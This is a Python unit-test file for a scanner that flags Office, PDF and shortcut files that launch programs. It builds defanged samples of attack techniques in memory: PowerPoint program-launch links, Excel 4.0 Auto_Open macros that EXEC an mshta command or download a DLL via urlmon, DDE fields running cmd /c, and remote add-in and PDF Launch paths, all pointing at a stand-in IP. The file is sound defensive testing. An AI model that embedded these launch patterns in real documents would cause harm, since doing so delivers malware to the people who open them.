# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""The rarer ways in which an Office document starts something (officeways.py). The documents are built in memory and hold only the letters
that make a rule speak; telling words are split up and the addresses lead nowhere."""
import html
import struct
import time
import unittest

from tests import _env  # noqa: F401
import engine as E
import officeways as W
from tests.test_attached_files import plain as P, rate, zipped
from tests.test_deep_documents import compound

RISKY = ('high', 'critical')
BARE = 'http' + '://45.83.12.9'
COMMAND = P('ms~~hta ') + BARE + P('/a.h~~ta')
SHELL = P('c~~md')
esc = html.escape


def why(r):
    return ' | '.join(x[1] for x in r['reasons'])


def relation(kind, target):
    return f'<Relationships><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/{kind}" Target="{esc(target)}" TargetMode="External"/></Relationships>'


def show(action, target, how='Click'):
    slide = f'<p:sld><p:cNvPr id="2" name="a"><a:hlink{how} r:id="rId1" action="ppaction://{action}"/></p:cNvPr></p:sld>'
    return zipped({'[Content_Types].xml': b'<Types/>', 'ppt/presentation.xml': b'<p/>', 'ppt/slides/slide1.xml': slide.encode(),
                   'ppt/slides/_rels/slide1.xml.rels': relation('hyperlink', target).encode()})


def sheet(*formulas, name='_xlnm.Auto_Open'):
    cells = ''.join(f'<c r="A{i}"><f>{esc(f)}</f></c>' for i, f in enumerate(formulas, 1))
    return zipped({'[Content_Types].xml': b'<Types/>', 'xl/workbook.xml': f'<workbook><definedNames><definedName name="{name}">M!$A$1</definedName></definedNames></workbook>'.encode(),
                   'xl/macrosheets/sheet1.xml': f'<xm:macrosheet><sheetData>{cells}</sheetData></xm:macrosheet>'.encode()})


def record(kind, body):
    return struct.pack('<HH', kind, len(body)) + body


def old_book(text, macro=1, name=b'\1', builtin=0x20, call=b'\x42\x01\x6e\x00'):
    formula = bytes(20) + b'\x17' + bytes([len(text), 0]) + text.encode() + call
    return (record(0x809, bytes(16)) + record(0x85, bytes(4) + bytes([0, macro, 1, 0]) + b'M') +
            record(0x18, struct.pack('<HBBH', builtin, 0, len(name), 5) + bytes(9) + name + bytes(5)) + record(6, formula) + record(10, b''))


def properties(place):
    text = f'<Properties><property name="_AssemblyLocation"><vt:lpwstr>{place}/x/a.vsto|0b2c8a8d-0000</vt:lpwstr></property></Properties>'
    return zipped({'[Content_Types].xml': b'<Types/>', 'word/document.xml': b'<w:document/>', 'docProps/custom.xml': text.encode()})


class Shapes(unittest.TestCase):
    def test_a_command(self):
        for target in (COMMAND, COMMAND.replace(' ', '%20')):
            for how in ('Click', 'MouseOver'):
                r = rate('a.ppsx', show('program', target, how))
                self.assertIn(r['level'], RISKY, why(r))
                self.assertIn(W.SHAPE, why(r))

    def old(self, target, action=2):
        text = target.encode('utf-16-le')
        atom = bytes(8) + bytes([action]) + bytes(7)
        inner = struct.pack('<HHI', 0, 0x0FF3, len(atom)) + atom + struct.pack('<HHI', 0x20, 0x0FBA, len(text)) + text
        return compound([('Current User', bytes(60)), ('PowerPoint Document', bytes(4000) + struct.pack('<HHI', 15, 0x0FF2, len(inner)) + inner + bytes(3000))])

    def test_the_old_format(self):
        r = rate('a.pps', self.old(COMMAND))
        self.assertIn(r['level'], RISKY, why(r))
        self.assertIn(W.SHAPE, why(r))
        self.assertIn(W.SHAPE_FAR, why(rate('a.ppt', self.old('\\\\45.83.12.9\\x\\a.exe'))))
        for target, action in (('C:\\Windows\\System32\\calc.exe', 2), ('C:\\Training\\player.exe', 2), ('NextPage', 1), ('explorer.exe C:\\Training', 2)):
            r = rate('a.ppt', self.old(target, action))
            self.assertLess(r['score'], 20, why(r))

    def test_a_program_far_away(self):
        for action in ('program', 'hlinkfile'):
            for target in ('file:///\\\\45.83.12.9\\x\\a.exe', 'file:///\\\\45.83.12.9@80\\x\\a.lnk'):
                self.assertIn(W.SHAPE_FAR, why(rate('a.pptx', show(action, target))))

    def test_shows_that_start_something_ordinary(self):
        for action, target in (('program', 'file:///C:\\Windows\\System32\\calc.exe'), ('program', 'C:\\Training\\player.exe'), ('hlinkfile', 'handout.pdf'),
                               ('program', 'explorer.exe C:\\Training'), ('hlinkfile', 'file:///\\\\server\\share\\plan.xlsx'), ('hlinksldjump', 'slide2.xml')):
            with self.subTest(target):
                r = rate('a.pptx', show(action, target))
                self.assertLess(r['score'], 20, why(r))


class Sheets(unittest.TestCase):
    def test_what_runs_by_itself(self):
        run = P('EX~~EC')
        letters = '&'.join(f'CHAR({ord(x)})' for x in COMMAND[:6]) + '&"' + COMMAND[6:] + '"'
        for f in (f'{run}("{COMMAND}")', f'{run}({letters})', P('CALL("url~~mon","U","JJCCJJ",0,"') + BARE + '/a.dll","C:\\x\\a.dll",0,0)'):
            for name in ('_xlnm.Auto_Open', 'auto_close', 'Auto_Open_2'):
                with self.subTest((f[:5], name)):
                    r = rate('a.xlsm', sheet(f, name=name))
                    self.assertIn(W.SHEET_FAR, why(r))
                    self.assertIn(r['level'], RISKY)

    def test_old_workbooks_that_calculate(self):
        for f in ('GET.CELL(7,A1)', 'CALL("solver32.dll","Solve","J",1)', 'FORMULA("=A1+1",B2)', 'GET.WORKBOOK(1)', 'RETURN()'):
            with self.subTest(f):
                r = rate('a.xlsm', sheet(f))
                self.assertLess(r['score'], 20, why(r))
        self.assertLess(rate('a.xlsm', sheet(P('EX~~EC("own.exe")'), name='Prices'))['score'], 20)

    def test_the_old_format(self):
        bad = compound([('Workbook', old_book(COMMAND) + bytes(5000))])
        self.assertIn(W.SHEET_FAR, why(rate('a.xls', bad)))
        named = old_book(COMMAND, name=b'Auto_Open', builtin=0)
        self.assertEqual(W.old_workbook(named)[0], 45)
        for calm in (old_book(COMMAND, macro=0), old_book(COMMAND, name=b'\6'), old_book(COMMAND, name=b'Prices', builtin=0), old_book('abc', call=b'\x42\x01\x07\x00')):
            self.assertIsNone(W.old_workbook(calm))

    def test_the_binary_format(self):
        cell = b'\x17' + struct.pack('<H', len(COMMAND)) + COMMAND.encode('utf-16-le') + b'\x42\x01\x6e\x00'
        for name, points in (('_xlnm.Auto_Open', True), ('Prices', False)):
            z = zipped({'[Content_Types].xml': b'<Types/>', 'xl/workbook.bin': name.encode('utf-16-le'), 'xl/macrosheets/sheet1.bin': bytes(40) + cell})
            self.assertEqual(W.SHEET_FAR in why(rate('a.xlsb', z)), points)


class AddIns(unittest.TestCase):
    def test_where_it_comes_from(self):
        for place in (BARE, 'file://45.83.12.9', '\\\\files.example.org@ssl'):
            self.assertIn(W.ADDIN, why(rate('a.docx', properties(place))), place)
        for place in ('https://office.example.org', 'file://server/share', 'http://10.0.0.5', 'C:/Program Files/Tool'):
            r = rate('a.docx', properties(place))
            self.assertLess(r['score'], 20, (place, why(r)))


FIELD = '<w:r><w:fldChar w:fldCharType="begin"/></w:r><w:r><w:instrText>%s</w:instrText></w:r><w:r><w:fldChar w:fldCharType="end"/></w:r>'
WORD = '<?xml version="1.0"?><?mso-application progid="Word.Document"?><w:wordDocument xmlns:w="http://schemas.microsoft.com/office/word/2003/wordml">%s</w:wordDocument>'
EXCEL = '<?xml version="1.0"?><?mso-application progid="Excel.Sheet"?><Workbook xmlns="urn:schemas-microsoft-com:office:spreadsheet"><Cell ss:Formula="%s"/></Workbook>'
ODF = ('<office:document-content xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0">%s</office:document-content>')


class Texts(unittest.TestCase):
    def texts(self, service, topic):
        cell = f"={service}|'{topic}'!A0"
        field = esc(P('DDE~~AUTO ') + f'"{service}" "{topic}"', False)
        source = f'dde-application="{esc(service)}" office:dde-topic="{esc(topic)}" office:dde-item="x"/>'
        calc = ODF % f'<table:table-cell table:formula="{esc(P("of:=DD~~E") + chr(40) + chr(34) + service + chr(34) + ";" + chr(34) + topic + chr(34) + ";" + chr(34) + "x" + chr(34) + ")")}"/>'
        kind = b'application/vnd.oasis.opendocument.spreadsheet'
        return {('a.xml', 1): WORD % FIELD % field, ('a.doc', 2): WORD % FIELD % field, ('a.xml', 3): EXCEL % esc(cell), ('a.xls', 4): EXCEL % esc(cell),
                ('a.xls', 5): f'<html><table><tr><td>{esc(cell)}</td></tr></table></html>', ('a.xls', 6): f'a\tb\r\n{cell}\tx\r\n',
                ('a.ods', 7): zipped({'mimetype': kind, 'content.xml': calc.encode()}),
                ('a.ods', 8): zipped({'mimetype': kind, 'content.xml': (ODF % ('<office:dde-source office:' + source)).encode()}),
                ('a.odt', 9): zipped({'mimetype': kind, 'content.xml': (ODF % ('<text:dde-connection-decl office:' + source)).encode()})}

    def test_a_link_that_starts_a_command(self):
        for (name, n), data in self.texts(SHELL, '/c ' + COMMAND).items():
            with self.subTest((name, n)):
                r = rate(name, data if isinstance(data, bytes) else data.encode())
                self.assertIn(r['level'], RISKY, why(r))

    def test_ordinary_links(self):
        for service, topic in (('Excel', 'C:\\data\\prices.xlsx'), ('WinWord', 'report.docx'), ('MT4', 'BID'), ('soffice', 'prices.ods')):
            for (name, n), data in self.texts(service, topic).items():
                with self.subTest((service, name, n)):
                    r = rate(name, data if isinstance(data, bytes) else data.encode())
                    self.assertLess(r['score'], 20, why(r))

    def test_a_text_about_it_is_none(self):
        r = rate('notes.xml', ('<notes><p>' + esc(f"={SHELL}|'/c calc'!A0") + '</p></notes>').encode())
        self.assertLess(r['score'], 20, why(r))


class Far(unittest.TestCase):
    def test_shortcuts(self):
        for u, far in (('file://45.83.12.9/x/a.exe', True), ('file://45.83.12.9@80/x/a.lnk', True), ('file://files.example.org@ssl/x/a.js', True),
                       ('file://server/share/a.exe', False), ('file://10.0.0.5/x/a.exe', False), ('file://45.83.12.9/x/plan.pdf', False), ('https://example.org/a.exe', False)):
            with self.subTest(u):
                self.assertEqual(W.far_program(u), far)
                self.assertEqual(W.FAR_START in why(rate('a.url', f'[InternetShortcut]\r\nURL={u}\r\n'.encode())), far)

    def test_a_pdf(self):
        for place, far in (('\\\\\\\\45.83.12.9\\\\x\\\\a.exe', True), ('C:\\\\Tools\\\\a.exe', False)):
            b = b'%PDF-1.4\n1 0 obj\n<< /Type /Catalog /OpenAction << /S /Launch /F (' + place.encode() + b') >> >>\nendobj\n%%EOF\n'
            self.assertEqual(W.FAR_START in why(rate('a.pdf', b)), far)


class Limits(unittest.TestCase):
    def test_damaged(self):
        for good, name in ((show('program', COMMAND), 'a.pptx'), (sheet(P('EX~~EC("a")')), 'a.xlsm'), (compound([('Workbook', old_book(COMMAND) + bytes(5000))]), 'a.xls')):
            for cut in range(0, len(good), max(len(good) // 25, 1)):
                self.assertFalse(rate(name, good[:cut] + b'\xff\0' + good[cut + 2:]).get('error'))

    def test_made_to_take_long(self):
        n = 300_000
        for text in ('<a:hlink ' + 'a=' * n + 'ppaction://', 'ppaction://' + '<a:hlink' * n, 'ppaction://<a:hlinkClick ' + 'a="' * n):
            start = time.perf_counter()
            W.shapes(text, text)
            self.assertLess(time.perf_counter() - start, 4, text[:20])
        for text in ('char(' * n, 'call("' * n, '"&' * n, '" & ' * n, 'formula ' * n):
            start = time.perf_counter()
            W.macro_sheet([text], True)
            self.assertLess(time.perf_counter() - start, 4, text[:20])
        for text in ('name="_assemblylocation"' * 40_000, 'dde-source dde-topic="' * 40_000, '<' + 'a' * n, 'dde("' * n, 'urn:schemas-microsoft-com:office =' + 'a' * n + '|', 'x|' * n):
            start = time.perf_counter()
            W.add_in(text)
            W.links(text)
            W.flat(E.new_result(''), text, True, E.new_ctx())
            self.assertLess(time.perf_counter() - start, 6, text[:20])


if __name__ == '__main__':
    unittest.main()
